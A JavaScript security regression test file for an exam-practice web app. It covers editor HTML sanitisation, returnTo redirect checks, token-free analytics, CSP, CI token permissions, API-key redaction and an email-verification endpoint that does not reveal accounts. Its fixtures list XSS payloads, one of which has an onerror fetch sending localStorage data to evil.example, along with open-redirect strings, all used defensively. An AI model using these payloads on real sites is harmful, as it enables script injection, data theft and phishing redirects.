/**
 * SECURITY HARDENING (2026-12-06): THE PARTS OUTSIDE THE DATABASE
 *
 * Run with: node src/__tests__/security-hardening-static.test.mjs
 *
 * The database half is executed in security-hardening-db.test.mjs. This file
 * pins the rest, running real code where it can and reading source where the
 * code needs a browser or Deno:
 *
 *   [1] the question editors clean stored HTML before a contentEditable runs
 *       it: script goes, formulas, tables, images and links stay
 *   [2] the student login's returnTo uses the shared safeReturnTo: the
 *       custom-tests paths still pass, "/\host" and "/<tab>/host" do not
 *   [3] analytics never receive the #fragment a sign-in lands with, and
 *       Clarity waits until it is gone
 *   [4] response headers: the CSP gains object-src and base-uri, nothing that
 *       could block the app's own scripts, styles or Supabase calls
 *   [5] the deploy workflows run with a read-only GITHUB_TOKEN
 *   [6] Gemini keys never ride in an error message or a URL
 *   [7] parse-pdf, the old prototype, stays removed (owner's call, 2026-12-09)
 *   [8] fallback-verify: own redirect only, the gate, no account-revealing reply
 *   [9] fallback-verify RUN (Supabase client and Resend stubbed, the gate and
 *       generateLink modelled on the real ones): replies match for an address
 *       with an account waiting and one without, even on a second request and
 *       even space-padded; one cleaned-up address reaches the gate, generateLink
 *       and Resend; input that is not an address is refused before it is
 *       remembered; the limiter's memory has a ceiling; the IP comes only from
 *       cf-connecting-ip; only a missing gate falls back to the old path
 *  [10] the retired admin address: the console shell no longer opens for it
 *       (adminRoute.ts), and part 9 of the SQL rewrites each function naming
 *       it in place, never by dropping it, then checks that none is left
 *
 * Skips (exit 0) when esbuild, jsdom or dompurify is missing.
 */

import { createHash } from "crypto";
import { createRequire } from "module";
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "fs";
import { tmpdir } from "os";
import { dirname, join, resolve } from "path";
import { fileURLToPath, pathToFileURL } from "url";

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "../..");
const require = createRequire(resolve(ROOT, "package.json"));
const src = (p) => readFileSync(resolve(ROOT, p), "utf8").replace(/\r\n/g, "\n");

let build, JSDOM, createDOMPurify, katex;
try {
  ({ build } = require("esbuild"));
  ({ JSDOM } = require("jsdom"));
  createDOMPurify = require("dompurify");
  katex = require("katex");
} catch (e) {
  console.log(`\n  ⏭  ${e?.message?.split("\n")[0] ?? e} — skipping (needs esbuild, jsdom, dompurify, katex)`);
  process.exit(0);
}

let passed = 0;
let failed = 0;
const failures = [];
async function test(name, fn) {
  try {
    await fn();
    console.log(`  ✅ ${name}`);
    passed++;
  } catch (e) {
    console.log(`  ❌ ${name}`);
    console.log(`     → ${e?.message ?? e}`);
    failed++;
    failures.push({ name, error: e?.message ?? String(e) });
  }
}
function assert(condition, message) {
  if (!condition) throw new Error(message || "Assertion failed");
}
const show = (v) => JSON.stringify(v);

const TMP = mkdtempSync(join(tmpdir(), "security-hardening-static-"));
process.on("exit", () => rmSync(TMP, { recursive: true, force: true }));
async function bundle(entry, resolveDir, name) {
  const outfile = join(TMP, `${name}.mjs`);
  await build({
    stdin: { contents: entry, resolveDir, loader: "ts" },
    bundle: true,
    format: "esm",
    platform: "neutral",
    outfile,
    logLevel: "error",
  });
  return import(pathToFileURL(outfile).href);
}

console.log("\n🔒 Security hardening, outside the database\n");

// ── [1] editors ─────────────────────────────────────────────────────────────
console.log("[1] Question editors");

const { SANITIZE_CONFIG, EDITOR_SANITIZE_CONFIG } = await import(
  pathToFileURL(resolve(ROOT, "src/lib/sanitizeConfig.js")).href
);
const dom = new JSDOM("<!DOCTYPE html><body></body>");
const DOMPurify = createDOMPurify(dom.window);
const forEditor = (html) => DOMPurify.sanitize(html, EDITOR_SANITIZE_CONFIG);

await test("[1] the editor config is the render config plus contenteditable, nothing else", () => {
  const { ADD_ATTR: editorAttrs, ...editorRest } = EDITOR_SANITIZE_CONFIG;
  const { ADD_ATTR: renderAttrs, ...renderRest } = SANITIZE_CONFIG;
  assert(JSON.stringify(editorRest) === JSON.stringify(renderRest), JSON.stringify({ editorRest, renderRest }));
  assert(JSON.stringify(editorAttrs) === JSON.stringify([...renderAttrs, "contenteditable"]), JSON.stringify(editorAttrs));
});

await test("[1] script in stored question HTML is gone before the editor sees it", () => {
  const attacks = [
    '<img src="x" onerror="fetch(\'//evil.example/\'+localStorage.length)">',
    "<script>alert(1)</script>",
    '<a href="javascript:alert(1)">x</a>',
    '<iframe src="https://evil.example"></iframe>',
    '<svg onload="alert(1)"><circle r="1"/></svg>',
    '<div onmouseover="alert(1)">hover</div>',
    "<style>body{display:none}</style>",
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>',
  ];
  for (const html of attacks) {
    const out = forEditor(html);
    assert(!/onerror|onload|onmouseover|<script|javascript:|<iframe|<style/i.test(out), `${html}\n       → ${out}`);
  }
});

await test("[1] both editors' formula spans survive whole (contenteditable, data-latex, KaTeX inside)", () => {
  const formula = katex.renderToString("\\frac{a}{b}+x^2", { throwOnError: false, output: "htmlAndMathml" });
  const richText = `&nbsp;<span contenteditable="false" data-latex="\\frac{a}{b}+x^2" class="math-formula">${formula}</span>&nbsp;`;
  const questionForm = `<span class="katex-formula" contenteditable="false">${formula}</span>&nbsp;`;
  for (const html of [richText, questionForm]) {
    const out = forEditor(html);
    const body = new JSDOM(`<body>${out}</body>`).window.document.body;
    const span = body.querySelector("span[contenteditable]");
    assert(span && span.getAttribute("contenteditable") === "false", out.slice(0, 200));
    assert(body.querySelector(".katex") && body.querySelector("annotation"), "KaTeX html + MathML twin must survive");
  }
  const kept = new JSDOM(`<body>${forEditor(richText)}</body>`).window.document.querySelector("span[data-latex]");
  assert(kept?.getAttribute("data-latex") === "\\frac{a}{b}+x^2", "the formula source must survive");
});

await test("[1] the editors' own formatting survives: tables, colour, lists, links, storage images", () => {
  const html =
    '<table style="border-collapse: collapse; width: 100%; margin: 10px 0;"><tbody><tr><td style="border: 1px solid #ccc;">1</td></tr></tbody></table>' +
    '<font color="#ff0000">red</font><b>b</b><i>i</i><u>u</u><s>s</s><sub>2</sub><sup>3</sup>' +
    '<ul><li>one</li></ul><ol><li>two</li></ol>' +
    '<a href="https://example.org" target="_blank" rel="noopener noreferrer">link</a>' +
    '<img src="https://example.supabase.co/storage/v1/object/public/question-images/a.png" alt="fig">' +
    '<div class="passage-section" dir="rtl">passage</div>';
  const doc = new JSDOM(`<body>${forEditor(html)}</body>`).window.document;
  for (const selector of ["table[style] td[style]", "font[color]", "b", "i", "u", "s", "sub", "sup", "ul li", "ol li", 'a[href][target="_blank"]', "img[src^='https://']", "div.passage-section[dir]"]) {
    assert(doc.querySelector(selector), `${selector} was stripped`);
  }
});

await test("[1] both editors load stored HTML only through sanitizeEditorHtml", () => {
  const questionForm = src("src/components/QuestionForm.tsx");
  const richText = src("src/components/RichTextEditor.tsx");
  assert(/textareaRef\.current\.innerHTML = sanitizeEditorHtml\(text\);/.test(questionForm), "QuestionForm");
  assert(/textareaRef\.current\.innerHTML = sanitizeEditorHtml\(value\);/.test(richText), "RichTextEditor");
  for (const [name, code] of [["QuestionForm", questionForm], ["RichTextEditor", richText]]) {
    assert(!/innerHTML = (text|value);/.test(code), `${name} still assigns raw stored HTML`);
    assert(/import \{ sanitizeEditorHtml \} from "@\/lib\/sanitizeHtml";/.test(code), `${name} import`);
  }
  assert(
    /DOMPurify\.sanitize\(html, EDITOR_SANITIZE_CONFIG as never\)/.test(src("src/lib/sanitizeHtml.ts")),
    "sanitizeEditorHtml must use EDITOR_SANITIZE_CONFIG"
  );
});

// ── [2] returnTo ────────────────────────────────────────────────────────────
console.log("\n[2] Student login returnTo");

const intent = await bundle('export * from "./authReturnIntent.ts";', resolve(ROOT, "src/lib"), "intent");

await test("[2] the paths the app sends survive, query string and all", () => {
  for (const path of [
    "/marketplace",
    "/custom-tests",
    "/custom-tests/new?step=setup",
    "/custom-tests/3f2b8c1e-9d4a-4c55-a1b2-0c9e8d7f6a5b",
    "/custom-tests/share/AbC123",
    "/live/join?code=ABCD",
  ]) {
    assert(intent.safeReturnTo(path) === path, path);
  }
});

await test("[2] every way off the site is refused", () => {
  for (const evil of [
    "//evil.example",
    "/\\evil.example",
    "/\tevil.example",
    "/\n/evil.example",
    "https://evil.example",
    "javascript:alert(1)",
    "\\\\evil.example",
    " /marketplace",
    "",
    null,
  ]) {
    assert(intent.safeReturnTo(evil) === undefined, JSON.stringify(evil));
  }
});

await test("[2] StudentAuth decides returnTo with safeReturnTo, not its own startsWith rule", () => {
  const page = src("src/pages/StudentAuth.tsx");
  assert(/const returnTo = safeReturnTo\(rawReturnTo\) \?\? null;/.test(page), "returnTo");
  assert(/import \{ safeReturnTo \} from "@\/lib\/authReturnIntent";/.test(page), "import");
  assert(!/startsWith\("\/\/"\)/.test(page), "the old check is still there");
});

// ── [3] analytics ───────────────────────────────────────────────────────────
console.log("\n[3] Analytics and session recording");

await test("[3] GA's page_location is origin + path + query, never the #fragment", () => {
  const ga = src("src/components/GoogleAnalytics.tsx");
  assert(
    /page_location: `\$\{window\.location\.origin\}\$\{window\.location\.pathname\}\$\{window\.location\.search\}`/.test(ga),
    "page_location"
  );
  assert(!/window\.location\.href/.test(ga), "window.location.href still reaches GA");
});

const clarity = src("src/components/MicrosoftClarity.tsx");
await test("[3] Clarity recognises a sign-in landing, and only that", () => {
  const m = /const AUTH_TOKEN_IN_URL = (\/.*\/);/.exec(clarity);
  assert(m, "AUTH_TOKEN_IN_URL not found");
  const re = new Function(`return ${m[1]}`)();
  for (const url of [
    "#access_token=eyJ&expires_in=3600&refresh_token=abc&token_type=bearer&type=signup",
    "#provider_token=ya29&access_token=eyJ",
    "#expires_in=3600&refresh_token=abc",
    "?access_token=eyJ",
  ]) {
    assert(re.test(url), url);
  }
  for (const url of ["#section-2", "?code=4f1e", "?returnTo=/custom-tests", "#error=access_denied&error_description=x", ""]) {
    assert(!re.test(url), url);
  }
});

await test("[3] Clarity's tag is held back while the token is in the URL", () => {
  assert(/if \(injected\.current \|\| !authTokensInUrl\(\)\) \{\s*start\(\);/.test(clarity), "start gate");
  assert(/window\.addEventListener\("hashchange", check\)/.test(clarity), "hashchange");
  assert(/window\.setInterval\(check, CLEAN_URL_POLL_MS\)/.test(clarity), "poll (replaceState fires no event)");
  assert(/stopWaiting\(\);\s*\};\s*\}, \[pathname\]\);/.test(clarity), "cleanup on unmount");
});

// ── [4] headers ─────────────────────────────────────────────────────────────
console.log("\n[4] Response headers");

const vercel = JSON.parse(src("vercel.json"));
await test("[4] the CSP adds object-src 'none' and base-uri 'self' to frame-ancestors", () => {
  const all = vercel.headers.find((h) => h.source === "/(.*)").headers;
  const csp = all.find((h) => h.key === "Content-Security-Policy")?.value ?? "";
  for (const part of ["frame-ancestors 'self'", "object-src 'none'", "base-uri 'self'"]) assert(csp.includes(part), csp);
  for (const risky of ["script-src", "style-src", "connect-src", "default-src", "img-src"]) {
    assert(!csp.includes(risky), `${risky} could block the app itself; it needs its own rollout: ${csp}`);
  }
});

await test("[4] the build command still runs the prerender step", () => {
  assert(vercel.buildCommand === "vite build && node scripts/prerender.mjs", vercel.buildCommand);
});

// ── [5] workflows ───────────────────────────────────────────────────────────
console.log("\n[5] Deploy workflows");

await test("[5] both deploy workflows hold a read-only GITHUB_TOKEN", () => {
  for (const f of [".github/workflows/deploy-ai-pdf-import.yml", ".github/workflows/deploy-topic-tagger.yml"]) {
    assert(/^permissions:\n  contents: read$/m.test(src(f)), f);
  }
});

// ── [6] Gemini keys ─────────────────────────────────────────────────────────
console.log("\n[6] Gemini keys");

const gemini = await bundle(
  'export { withoutKey } from "./gemini.ts";',
  resolve(ROOT, "supabase/functions/ai-pdf-import"),
  "gemini"
);
const KEY = "AIzaSyFAKE-key_000+/=";

await test("[6] withoutKey takes the key out, raw, URL-encoded, or as any key= parameter", () => {
  const deno = `error sending request for url (https://generativelanguage.googleapis.com/v1beta/interactions/abc?key=${encodeURIComponent(KEY)}): connection reset`;
  for (const message of [deno, `bad key ${KEY} here`, "GET /x?alt=json&key=someOtherSecret&y=1"]) {
    const out = gemini.withoutKey(message, KEY);
    assert(!out.includes(KEY) && !out.includes(encodeURIComponent(KEY)) && !/key=(?!\[key\])/.test(out), out);
  }
  assert(gemini.withoutKey("plain message", KEY) === "plain message", "an ordinary message is untouched");
});

await test("[6] both of callOnce's error paths go through withoutKey", () => {
  const code = src("supabase/functions/ai-pdf-import/gemini.ts");
  assert(/message: withoutKey\(error\.message, key\)/.test(code), "Gemini's own error body");
  assert(/withoutKey\(e instanceof Error \? e\.message : String\(e\), key\)/.test(code), "network errors");
});

// ── [7] parse-pdf ───────────────────────────────────────────────────────────
// The old prototype ran Gemini for any creator, past the AI import permission.
// The owner had it removed on 2026-12-09 (runbook item 4): nothing may bring it
// back without the same decision.
console.log("\n[7] parse-pdf (removed 2026-12-09)");

await test("[7] the function, its config block and every caller are gone", () => {
  assert(!existsSync(resolve(ROOT, "supabase/functions/parse-pdf")), "supabase/functions/parse-pdf is back");
  assert(!src("supabase/config.toml").includes("[functions.parse-pdf]"), "config.toml has a parse-pdf block again");
  for (const f of ["src/pages/ExamDetail.tsx", "src/components/CreateExamDialog.tsx"]) {
    assert(!src(f).includes("parse-pdf"), `${f} calls parse-pdf again`);
  }
});

// ── [8] fallback-verify ─────────────────────────────────────────────────────
console.log("\n[8] fallback-verify");

const fallback = src("supabase/functions/fallback-verify/index.ts");
await test("[8] the link lands only on this site's /verified page", () => {
  assert(/redirectTo: safeRedirect\(redirectTo\)/.test(fallback), "redirectTo must pass through safeRedirect");
  assert(!/redirectTo: redirectTo \|\| undefined/.test(fallback), "the caller's redirect is still used raw");
  assert(/url\.pathname === "\/verified"/.test(fallback), "path pinned");
});

await test("[8] it asks fallback_verify_gate, and an unknown address gets the 'sent' reply", () => {
  assert(/rpc\("fallback_verify_gate", \{\s*p_email: address,\s*p_ip: clientIp\(req\),/.test(fallback), "gate call");
  assert(/const address = email\.trim\(\)\.toLowerCase\(\);/.test(fallback), "one cleaned-up address");
  assert(/generateLink\(\{\s*type: "signup",\s*email: address,/.test(fallback), "generateLink gets the same address");
  assert(/to: \[address\]/.test(fallback), "Resend gets the same address");
  assert(/\} else if \(gate !== "ok"\) \{\s*return SENT\(\);/.test(fallback), "no_account answers as sent");
  assert(!/JSON\.stringify\(\{ error: linkError\.message \}\)/.test(fallback), "Supabase's account-state message is echoed");
});

// ── [9] fallback-verify, run ────────────────────────────────────────────────
// The function itself, bundled with its Supabase client swapped for a stub and
// fetch answering for Resend. Each scenario gets a fresh module, so the
// in-memory 30-second limit starts empty.
console.log("\n[9] fallback-verify, run");

const ESM_CLIENT = "https://esm.sh/@supabase/supabase-js@2";
writeFileSync(
  join(TMP, "fv-supabase-stub.mjs"),
  `export function createClient() {
     const fv = globalThis.__fv;
     return {
       rpc: async (name, args) => { fv.calls.push(["rpc", name, args]); return fv.gate(args); },
       auth: { admin: { generateLink: async (params) => { fv.calls.push(["generateLink", params]); return fv.link(params); } } },
     };
   }`
);
const fvOut = join(TMP, "fallback-verify.mjs");
await build({
  stdin: { contents: fallback.replace(ESM_CLIENT, "./fv-supabase-stub.mjs"), resolveDir: TMP, loader: "ts" },
  bundle: true,
  format: "esm",
  platform: "neutral",
  outfile: fvOut,
  logLevel: "error",
});

const FV_ENV = {
  SUPABASE_URL: "https://ref.supabase.co",
  SUPABASE_SERVICE_ROLE_KEY: "service-key",
  RESEND_API_KEY: "re_test",
  SITE_URL: "https://mocksetu.in",
};
const LINK_OK = async () => ({ data: { properties: { action_link: "https://ref.supabase.co/auth/v1/verify?token=t" } }, error: null });
const LINK_4XX = async () => ({ data: null, error: { status: 422, message: "Email address already confirmed" } });
// The real gate: lower(btrim(p_email)), and btrim drops only spaces.
const gateSays = (waiting) => async (args) => ({
  data: waiting.has(String(args.p_email).replace(/^ +| +$/g, "").toLowerCase()) ? "ok" : "no_account",
  error: null,
});
// Supabase Auth's generateLink: validateEmail (length, then the checkmail
// format, which a space fails), then lower-case; only an account still waiting
// for verification gets a signup link.
const CHECKMAIL = /^[a-zA-Z0-9.!#$%&'*+/=?^_`{|}~-]+@[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?(?:\.[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?)*$/;
const goTrueLink = (waiting) => async ({ email }) => {
  if (email.length > 255 || !CHECKMAIL.test(email)) {
    return { data: null, error: { status: 400, message: "Unable to validate email address: invalid format" } };
  }
  if (!waiting.has(email.toLowerCase())) return { data: null, error: { status: 400, message: "User not found" } };
  return LINK_OK();
};

const realFetch = globalThis.fetch;
const realWarn = console.warn;
const realError = console.error;
globalThis.fetch = async (url, init) => {
  if (String(url).startsWith("https://api.resend.com/")) {
    globalThis.__fv.sent.push(JSON.parse(init.body).to[0]);
    return new Response(JSON.stringify({ id: "email_1" }), { status: 200, headers: { "content-type": "application/json" } });
  }
  throw new Error(`unexpected network call: ${url}`);
};
console.warn = () => {};
console.error = () => {};

let fvLoads = 0;
async function loadFallbackVerify({ gate, link = LINK_OK }) {
  globalThis.__fv = { calls: [], sent: [], gate, link };
  let handler;
  globalThis.Deno = { env: { get: (k) => FV_ENV[k] }, serve: (fn) => { handler = fn; } };
  await import(`${pathToFileURL(fvOut).href}?load=${++fvLoads}`);
  return handler;
}
async function ask(handler, email, { headers = {}, redirectTo = "https://mocksetu.in/verified" } = {}) {
  const res = await handler(
    new Request("https://ref.supabase.co/functions/v1/fallback-verify", {
      method: "POST",
      headers: { "content-type": "application/json", ...headers },
      body: JSON.stringify({ email, redirectTo }),
    })
  );
  return { status: res.status, body: await res.json() };
}
const calls = (kind) => globalThis.__fv.calls.filter(([k]) => k === kind);

try {
  await test("[9] an address with an account waiting and one without get the same replies, second request included", async () => {
    const waiting = new Set(["pending@example.in"]);
    const fn = await loadFallbackVerify({ gate: gateSays(waiting), link: goTrueLink(waiting) });
    const replies = {};
    for (const email of ["pending@example.in", "nobody@example.in"]) {
      replies[email] = [await ask(fn, email), await ask(fn, email)];
    }
    const [p1, p2] = replies["pending@example.in"];
    const [n1, n2] = replies["nobody@example.in"];
    assert(p1.status === 200 && show(p1) === show(n1), "first replies differ: " + show([p1, n1]));
    assert(p2.status === 429 && n2.status === 429, "second replies differ: " + show([p2, n2]));
    assert(globalThis.__fv.sent.length === 1 && globalThis.__fv.sent[0] === "pending@example.in", show(globalThis.__fv.sent));
  });

  await test("[9] space-padded, the two still get the same replies, and the e-mail goes to the clean address", async () => {
    const waiting = new Set(["pending@example.in"]);
    const fn = await loadFallbackVerify({ gate: gateSays(waiting), link: goTrueLink(waiting) });
    const padded = await ask(fn, " Pending@Example.in ");
    const nobody = await ask(fn, " nobody@example.in ");
    assert(padded.status === 200 && show(padded) === show(nobody), "replies differ: " + show([padded, nobody]));
    assert(show(calls("rpc").map(([, , a]) => a.p_email)) === show(["pending@example.in", "nobody@example.in"]), show(calls("rpc")));
    assert(show(calls("generateLink").map(([, p]) => p.email)) === show(["pending@example.in"]), show(calls("generateLink")));
    assert(show(globalThis.__fv.sent) === show(["pending@example.in"]), show(globalThis.__fv.sent));
  });

  await test("[9] input that is not an address: 400, before the limiter or the gate sees it", async () => {
    const fn = await loadFallbackVerify({ gate: gateSays(new Set()) });
    for (const junk of ["   ", "no-at-sign", "@", "x".repeat(300) + "@example.in", "y".repeat(1_000_000)]) {
      const r = await ask(fn, junk);
      assert(r.status === 400, show([junk.slice(0, 20), r]));
    }
    assert(calls("rpc").length === 0 && calls("generateLink").length === 0, show(globalThis.__fv.calls).slice(0, 200));
    // Not remembered either: the same text once more is refused for what it is, not held for 30 seconds.
    assert((await ask(fn, "no-at-sign")).status === 400, "junk was remembered by the limiter");
  });

  await test("[9] the limiter's memory has a ceiling: past 10,000 addresses the oldest is forgotten, the newest still held", async () => {
    const fn = await loadFallbackVerify({ gate: gateSays(new Set()) });
    for (let i = 0; i <= 10_000; i++) {
      const r = await ask(fn, `flood${i}@example.in`);
      if (r.status !== 200) throw new Error(`request ${i}: ${show(r)}`);
    }
    assert((await ask(fn, "flood10000@example.in")).status === 429, "the newest address was forgotten");
    assert((await ask(fn, "flood0@example.in")).status === 200, "the oldest address is still held: the map grew past its ceiling");
  });

  await test("[9] the 30 seconds are per address, whatever its case", async () => {
    const fn = await loadFallbackVerify({ gate: gateSays(new Set()) });
    assert((await ask(fn, "Someone@Example.in")).status === 200, "first");
    assert((await ask(fn, " someone@example.in ")).status === 429, "the same address in another case got through");
  });

  await test("[9] the IP comes only from cf-connecting-ip, never from a header the caller writes", async () => {
    const fn = await loadFallbackVerify({ gate: gateSays(new Set()) });
    await ask(fn, "a@example.in", { headers: { "x-forwarded-for": "1.2.3.4, 5.6.7.8", "x-real-ip": "9.9.9.9" } });
    await ask(fn, "b@example.in", { headers: { "cf-connecting-ip": " 203.0.113.9 ", "x-forwarded-for": "1.2.3.4" } });
    const ips = calls("rpc").map(([, , args]) => args.p_ip);
    assert(show(ips) === show([null, "203.0.113.9"]), show(ips));
  });

  await test("[9] the gate says no account: the 'sent' reply, and nothing is generated or sent", async () => {
    const fn = await loadFallbackVerify({ gate: gateSays(new Set()) });
    const r = await ask(fn, "nobody@example.in");
    assert(r.status === 200 && r.body.success === true, show(r));
    assert(calls("generateLink").length === 0 && globalThis.__fv.sent.length === 0, show(globalThis.__fv.calls));
  });

  await test("[9] the gate says throttled: 429, nothing sent", async () => {
    const fn = await loadFallbackVerify({ gate: async () => ({ data: "throttled", error: null }) });
    const r = await ask(fn, "pending@example.in");
    assert(r.status === 429 && globalThis.__fv.sent.length === 0, show(r));
  });

  await test("[9] any gate failure other than 'not installed' stops the send (no silent fall-back)", async () => {
    const fn = await loadFallbackVerify({
      gate: async () => ({ data: null, error: { code: "XX000", message: "database unavailable" } }),
    });
    const r = await ask(fn, "anyone@example.in");
    assert(r.status === 500, show(r));
    assert(calls("generateLink").length === 0 && globalThis.__fv.sent.length === 0, show(globalThis.__fv.calls));
  });

  await test("[9] gate not installed yet (PGRST202): the old path runs, and its 4xx still reads as sent", async () => {
    const missing = async () => ({ data: null, error: { code: "PGRST202", message: "Could not find the function" } });
    const fn = await loadFallbackVerify({ gate: missing });
    const ok = await ask(fn, "pending@example.in");
    assert(ok.status === 200 && globalThis.__fv.sent.length === 1, show([ok, globalThis.__fv.sent]));
    const fn4 = await loadFallbackVerify({ gate: missing, link: LINK_4XX });
    const quiet = await ask(fn4, "nobody@example.in");
    assert(quiet.status === 200 && quiet.body.success === true, show(quiet));
  });

  await test("[9] a 4xx from the link reads as sent even after the gate said yes (no reply that depends on the account)", async () => {
    const fn = await loadFallbackVerify({ gate: gateSays(new Set(["pending@example.in"])), link: LINK_4XX });
    const r = await ask(fn, "pending@example.in");
    const n = await ask(fn, "nobody@example.in");
    assert(r.status === 200 && show(r) === show(n), show([r, n]));
    assert(globalThis.__fv.sent.length === 0, show(globalThis.__fv.sent));
  });

  await test("[9] a 5xx from the link is still reported (it says nothing about the account)", async () => {
    const fn = await loadFallbackVerify({
      gate: gateSays(new Set(["pending@example.in"])),
      link: async () => ({ data: null, error: { status: 503, message: "auth down" } }),
    });
    const r = await ask(fn, "pending@example.in");
    assert(r.status === 500 && globalThis.__fv.sent.length === 0, show(r));
  });

  await test("[9] the link only ever returns to this site's /verified page", async () => {
    const fn = await loadFallbackVerify({ gate: gateSays(new Set(["p1@example.in", "p2@example.in"])) });
    await ask(fn, "p1@example.in", { redirectTo: "https://evil.example/verified" });
    await ask(fn, "p2@example.in", { redirectTo: "https://mocksetu.in/verified?next=/x" });
    const targets = calls("generateLink").map(([, params]) => params.options?.redirectTo ?? null);
    assert(show(targets) === show([null, "https://mocksetu.in/verified"]), show(targets));
  });
} finally {
  globalThis.fetch = realFetch;
  console.warn = realWarn;
  console.error = realError;
  delete globalThis.Deno;
  delete globalThis.__fv;
}

// ── [10] the retired admin address ──────────────────────────────────────────
console.log("\n[10] The retired admin address");
{
  // The addresses come out of the migrations, as in the database half.
  const mig = (f) => src(`supabase/migrations/${f}`);
  const gate = /auth\.jwt\(\) ->> 'email' NOT IN \('([^']+)', '([^']+)'\)/.exec(mig("20261128000000_profiles_last_active.sql"));
  const official = /lower\(u\.email\) = '([^']+)'/.exec(mig("20260818000000_public_profiles_view.sql"))?.[1];
  const retired = gate ? [gate[1], gate[2]].find((e) => e !== official) : undefined;
  const sha = (s) => createHash("sha256").update(s).digest("hex");

  await test("[10] the admin console shell no longer opens for the retired address, and still opens for the admin who stays", () => {
    assert(official && retired && [gate[1], gate[2]].includes(official), "addresses not found in the migrations: " + show(gate));
    const digests = [...src("src/lib/adminRoute.ts").matchAll(/"([0-9a-f]{64})"/g)].map((m) => m[1]);
    assert(!digests.includes(sha(retired)), "adminRoute.ts still lets the retired address open the console");
    assert(digests.includes(sha(official)), "adminRoute.ts no longer lets the admin who stays open the console");
  });

  await test("[10] part 9 rewrites each function naming it in place, never by dropping it, and the self-check looks for leftovers", () => {
    const sql = mig("20261206000000_security_hardening.sql");
    const start = sql.indexOf("-- 9. The retired admin address loses every admin power");
    const end = sql.indexOf("NOTIFY pgrst", start);
    assert(start > 0 && end > start, "part 9 not found before NOTIFY pgrst");
    const part9 = sql.slice(start, end);
    assert(part9.includes(`AND p.prosrc ILIKE '%${retired}%'`), "part 9 does not pick functions by the retired address");
    assert(part9.includes("v_def := pg_get_functiondef(r.oid);") && part9.includes("EXECUTE v_def;"), "part 9 does not re-run each function's own definition");
    assert(!/DROP\s+FUNCTION/i.test(part9), "part 9 drops a function: Supabase's default grants would come back with it");
    const check = sql.slice(sql.indexOf("-- 9. No function lets the retired admin address in"));
    assert(check.includes(`p.prosrc ILIKE '%${retired}%'`) && check.includes("RAISE EXCEPTION 'the retired admin address still gets into %'"), "the self-check does not look for the retired address");
    assert(check.includes(`prosrc LIKE '%''${official}''%'`), "the self-check does not confirm the Overview tiles let the admin who stays in");
  });
}

console.log(`\n${passed} passed, ${failed} failed`);
if (failed > 0) {
  for (const f of failures) console.log(`  ✗ ${f.name}\n    ${f.error}`);
  process.exit(1);
}
